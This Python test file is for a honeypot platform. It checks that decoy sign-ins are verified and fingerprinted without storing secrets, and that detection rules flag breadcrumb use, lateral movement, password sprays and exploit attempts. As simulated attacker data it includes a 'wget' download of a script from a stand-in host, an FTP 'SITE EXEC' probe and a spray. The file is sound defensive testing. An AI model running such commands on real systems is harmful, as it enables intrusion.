"""What the manager keeps of a sign-in on a protocol decoy (credentials.py): challenge-responses tested and
fingerprinted, never stored; cleartext encrypted only for research; the capture level a sensor is told; and the
contract that carries all of it (contracts.Detail version 2)."""
import hashlib
import hmac
import json
import os
import uuid
from datetime import datetime, timezone

import pytest
from django.test import Client as HttpClient
from django.test import override_settings

from deceptionfield import capture, credentials, services, wire
from deceptionfield.contracts import Detail, Manifest
from deceptionfield.models import CanaryToken, Finding, Observation, Sensor

T0 = datetime(2026, 12, 1, 12, tzinfo=timezone.utc)
KEY = b"k" * 32
CIPHER = credentials.fernet("test-secret")
HONEY = "Spring-Lure-2026!"
CHALLENGE = bytes.fromhex("0123456789abcdef")


def ntlmv2(password, user="svc-backup", domain="CORP"):
    blob = bytes.fromhex("0101000000000000") + os.urandom(16) + b"\x00" * 4
    return CHALLENGE, ntlmv2_response(password, user, domain, blob)


def ntlmv2_response(password, user, domain, blob):
    return credentials.ntlmv2_proof(password, user, domain, CHALLENGE, blob) + blob


def test_md4_nt_hash_and_the_ms_nlmp_vectors():
    assert credentials._md4(b"abc").hex() == "a448017aaf21d8525fc10ae87aa6729d"
    assert credentials.nt_hash("password").hex() == "8846f7eaee8fb117ad06bdd830b7586c"
    # MS-NLMP 4.2.2: NTLMv1 response of "Password" to 0123456789abcdef.
    assert credentials.ntlmv1_response("Password", CHALLENGE).hex() == "67c43011f30298a2ad35ece64f16331c44bdbed927841f94"
    # MS-NLMP 4.2.4: NTProofStr of User/Domain/Password with the specification's temp blob.
    temp = bytes.fromhex("01010000000000000000000000000000aaaaaaaaaaaaaaaa00000000"
                         "02000c0044006f006d00610069006e0001000c005300650072007600650072000000000000000000")
    assert credentials.ntlmv2_proof("Password", "User", "Domain", CHALLENGE, temp).hex() == \
        "68cd0ab851e51c96aabc927bebef6a1c"


@pytest.mark.parametrize("scheme, make", [
    ("ntlmv2", lambda pw, ch: credentials.ntlmv2_proof(pw, "u", "D", ch, b"\x01" * 28) + b"\x01" * 28),
    ("ntlmv1", credentials.ntlmv1_response),
    ("mysql-native", credentials.mysql_native),
    ("mysql-sha2", credentials.mysql_sha2),
    ("vnc", lambda pw, ch: credentials.vnc_response(pw, ch)),
])
def test_every_scheme_answers_only_for_its_password(scheme, make):
    challenge = bytes(range(16)) if scheme == "vnc" else bytes(range(20)) if scheme.startswith("mysql") else CHALLENGE
    response = make(HONEY, challenge)
    assert credentials.answers(scheme, HONEY, challenge, response, "u", "D")
    assert not credentials.answers(scheme, "Wrong" + HONEY, challenge, response, "u", "D")


def ftp_detail(password="qwerty", research=True):
    detail = capture.stream(b"USER root\r\nPASS x\r\n", 40, 0.2, facts={"server": "vsftpd"})
    detail["credential"] = capture.credential("ftp", "root", password, research)
    return detail


def test_a_cleartext_is_kept_only_encrypted_and_only_for_research():
    stored = credentials.store(Detail.model_validate(ftp_detail()).stored(), KEY, CIPHER, "research")
    credential = stored["credential"]
    assert "password" not in credential and "qwerty" not in json.dumps(stored)
    assert credentials.reveal(credential, CIPHER) == "qwerty"
    assert credential["shape"] == {"length": 6, "classes": "l", "mask": "llllll"}
    assert credential["common"] is True  # qwerty is on the list.
    assert credentials.reveal(credential, credentials.fernet("another-secret")) is None
    # A standard sensor's cleartext is dropped, whatever it sent: shape and keyed digest stay.
    standard = credentials.store(Detail.model_validate(ftp_detail()).stored(), KEY, CIPHER, "standard")["credential"]
    assert "secret_enc" not in standard and "password" not in standard and standard["shape"]["length"] == 6
    assert standard["password_digest"] == credential["password_digest"]  # The same fingerprint either way.


def test_a_challenge_response_is_tested_fingerprinted_and_never_stored():
    challenge, response = ntlmv2(HONEY)
    detail = capture.stream(b"", 300, 0.1, facts={"dialects": "0202,0210,0311"}, tool_fp="fedcba9876543210")
    detail["credential"] = capture.credential("ntlm", "svc-backup", None, True, domain="CORP", workstation="KALI",
                                              ntlm={"version": "v2", "flags": "e2088297", "os": "10.0.19041"},
                                              challenge={"scheme": "ntlmv2", "challenge": challenge.hex(),
                                                         "response": response.hex()})
    stored = credentials.store(Detail.model_validate(detail).stored(), KEY, CIPHER, "research",
                               [("other", "honey:ad_user:1"), (HONEY, "breadcrumb:7")])
    credential = stored["credential"]
    assert credential["match"] == "breadcrumb:7" and credential["scheme"] == "ntlmv2"
    assert credential["response_fp"] == credentials.keyed_fp(KEY, response)
    text = json.dumps(stored)
    assert "challenge" not in credential and response.hex() not in text and challenge.hex() not in text
    assert "secret_enc" not in credential  # Nothing in clear came, so nothing is encrypted.
    # Another password: tested, not matched, still never stored.
    other = credentials.store(Detail.model_validate(detail).stored(), KEY, CIPHER, "research", [("nope", "x")])
    assert "match" not in other["credential"] and response.hex() not in json.dumps(other)


def test_a_standard_sensor_matches_a_honey_password_by_its_digest():
    detail = capture.stream(b"", 0, 0)
    detail["credential"] = capture.credential("ldap-simple", "cn=svc", HONEY, research=False)
    assert "password" not in detail["credential"]
    stored = credentials.store(Detail.model_validate(detail).stored(), KEY, CIPHER, "standard", [(HONEY, "honey:x")])
    assert stored["credential"]["match"] == "honey:x"


def test_a_session_is_kept_only_for_research():
    detail = capture.stream(b"id\r\n", 10, 1)
    detail["session"] = capture.session(commands=["id", "uname -a", "wget http://198.51.100.7/x.sh"],
                                        urls=["http://198.51.100.7/x.sh"], logged_in=True)
    assert "session" in credentials.store(Detail.model_validate(detail).stored(), KEY, CIPHER, "research")
    assert "session" not in credentials.store(Detail.model_validate(detail).stored(), KEY, CIPHER, "standard")


def test_version_2_fits_its_bounds():
    detail = capture.stream(b"x", 0, 0, local="10.0.0.77", facts={f"f{n}": '"' * 300 for n in range(40)})
    detail["session"] = capture.session(commands=['"' * 999] * 999, urls=['"' * 999] * 999,
                                        files=[{"name": '"' * 999, "size": 1, "sha256": "a" * 64}] * 99)
    detail["credential"] = capture.credential("telnet", '"' * 999, '"' * 999, True, domain='"' * 999,
                                              workstation='"' * 999, client_name='"' * 999)
    size = len(Detail.model_validate(detail).model_dump_json(exclude_none=True, exclude_defaults=True))
    assert size <= capture.DETAIL_MAX


def test_ports_below_1024_and_protocol_decoys_go_only_to_an_agent_that_says_it_serves_them():
    manifest = Manifest.model_validate({
        "schema_version": 1, "site": "north", "sensor": "build", "assets": {},
        "listeners": [{"id": "smb", "protocol": "smb", "port": 445}, {"id": "redis", "protocol": "redis", "port": 16379},
                      {"id": "web", "protocol": "http", "port": 80}, {"id": "alt", "protocol": "http", "port": 18721}],
        "placements": []}).model_dump(mode="json")
    old = wire.for_capabilities(manifest, {"http", "tcp-banner", "file-decoy"})
    assert [row["id"] for row in old["listeners"]] == ["alt"]
    new = wire.for_capabilities(manifest, {"http", "smb", "redis", "privileged-ports"})
    assert new is manifest
    assert [row["id"] for row in wire.for_capabilities(manifest, {"http", "smb", "redis"})["listeners"]] == \
        ["redis", "alt"]


def event(sensor, listener, detail):
    return {"version": 1, "id": str(uuid.uuid4()), "revision": sensor.desired_id, "observed": T0.isoformat(),
            "listener": listener, "peer": "10.20.4.37", "placement": None, "action": "connect",
            "outcome": "accepted", "detail": detail}


@pytest.fixture
def smb_sensor(site_with_sensor):
    _, _, token = site_with_sensor
    manifest = {"schema_version": 1, "site": "north", "sensor": "build", "assets": {}, "placements": [],
                "listeners": [{"id": "smb", "protocol": "smb", "port": 445},
                              {"id": "ftp", "protocol": "ftp", "port": 21}]}
    return services.change("build", "apply", "t", manifest=services.validate_manifest(manifest)), token


def post(token, operation, body):
    return HttpClient().post(f"/wire/{operation}/", body, content_type="application/json",
                             HTTP_AUTHORIZATION=f"Bearer {token}")


def test_the_sync_answer_says_the_capture_level_and_a_sensor_may_be_set_back_to_standard(smb_sensor):
    sensor, token = smb_sensor
    report = {"contract": 4, "backlog": 0, "stored": None, "ack": None, "loss": None, "listeners": {}, "reached": {},
              "agent": {"version": "0.2.4", "os": "linux", "arch": "amd64", "mode": "network",
                        "capabilities": ["http", "tcp-banner", "smb", "ftp", "privileged-ports"]}}
    answer = post(token, "sync", report).json()
    assert answer["capture"] == "research" and answer["detail"] == 2
    assert [row["protocol"] for row in answer["manifest"]["listeners"]] == ["smb", "ftp"]
    with override_settings(CAPTURE_DEFAULT="standard"):
        assert post(token, "sync", report).json()["capture"] == "standard"
    Sensor.objects.filter(pk="build").update(capture="research")
    with override_settings(CAPTURE_DEFAULT="standard"):
        assert post(token, "sync", report).json()["capture"] == "research"  # The sensor's own setting wins.
    older = {**report, "agent": {**report["agent"], "capabilities": ["http", "tcp-banner"]}}
    assert post(token, "sync", older).json()["manifest"]["listeners"] == []


def test_a_breadcrumb_password_on_the_smb_decoy_is_matched_and_nothing_crackable_is_stored(smb_sensor, settings):
    sensor, token = smb_sensor
    CanaryToken.objects.create(site=sensor.site, kind="ad_user", label="svc", ident="a" * 26, match="corp\\svc-backup",
                               lure={"key": "k" * 43, "password": HONEY})
    challenge, response = ntlmv2(HONEY)
    detail = capture.stream(b"", 300, 0.1, facts={"dialects": "0202,0311"})
    detail["credential"] = capture.credential("ntlm", "svc-backup", None, True, domain="CORP", workstation="KALI",
                                              ntlm={"version": "v2", "flags": "e2088297"},
                                              challenge={"scheme": "ntlmv2", "challenge": challenge.hex(),
                                                         "response": response.hex()})
    ftp = ftp_detail("Summer2026")
    sent = [event(sensor, "smb", detail), event(sensor, "ftp", ftp)]
    assert post(token, "events", {"events": sent}).status_code == 200, post(token, "events", {"events": sent}).content
    smb, plain = (Observation.objects.get(event_id=row["id"]).detail for row in sent)
    assert smb["credential"]["match"].startswith("honey:ad_user:")
    assert smb["credential"]["domain"] == "CORP" and smb["credential"]["workstation"] == "KALI"
    everything = json.dumps(list(Observation.objects.values_list("detail", flat=True)))
    for secret in (response.hex(), challenge.hex(), "Summer2026", HONEY):
        assert secret not in everything
    assert credentials.reveal(plain["credential"], services.capture_cipher()) == "Summer2026"
    # The planted password outranks the domain sign-in it came with.
    assert sorted(Finding.objects.values_list("rule", flat=True)) == ["breadcrumb-followed", "decoy-credential-tried"]


def test_the_keyed_digest_is_an_hmac_of_what_the_sensor_sent():
    sent = capture.password("x")
    keyed = capture.keyed({"credential": dict(sent)}, KEY)["credential"]["password_digest"]
    assert keyed == hmac.new(KEY, f"1:{sent['password_digest']}".encode(), hashlib.sha256).hexdigest()[:8]


def test_a_domain_sign_in_on_smb_is_lateral_movement_and_a_spray_is_seen(smb_sensor):
    sensor, token = smb_sensor
    challenge, response = ntlmv2("whatever")
    detail = capture.stream(b"", 300, 0.1)
    detail["credential"] = capture.credential("ntlm", "j.smith", None, True, domain="CORP", workstation="PC-17",
                                              ntlm={"version": "v2", "flags": "e2088297"},
                                              challenge={"scheme": "ntlmv2", "challenge": challenge.hex(),
                                                         "response": response.hex()})
    sent = [event(sensor, "smb", detail)]
    sent += [event(sensor, "ftp", {**ftp_detail("Spring2026!"),
                                   "credential": capture.credential("ftp", f"user{n}", "Spring2026!", True)})
             for n in range(5)]
    sent.append(event(sensor, "ftp", {**ftp_detail(), "session": capture.session(commands=["SITE EXEC id"],
                                                                                 exploit="ftp-site-command")}))
    assert post(token, "events", {"events": sent}).status_code == 200
    rules = [Finding.objects.get(evidence__event_id=row["id"]).rule for row in sent]
    assert rules == ["decoy-lateral-movement"] + ["password-spray-detected"] * 5 + ["decoy-exploit-attempt"]
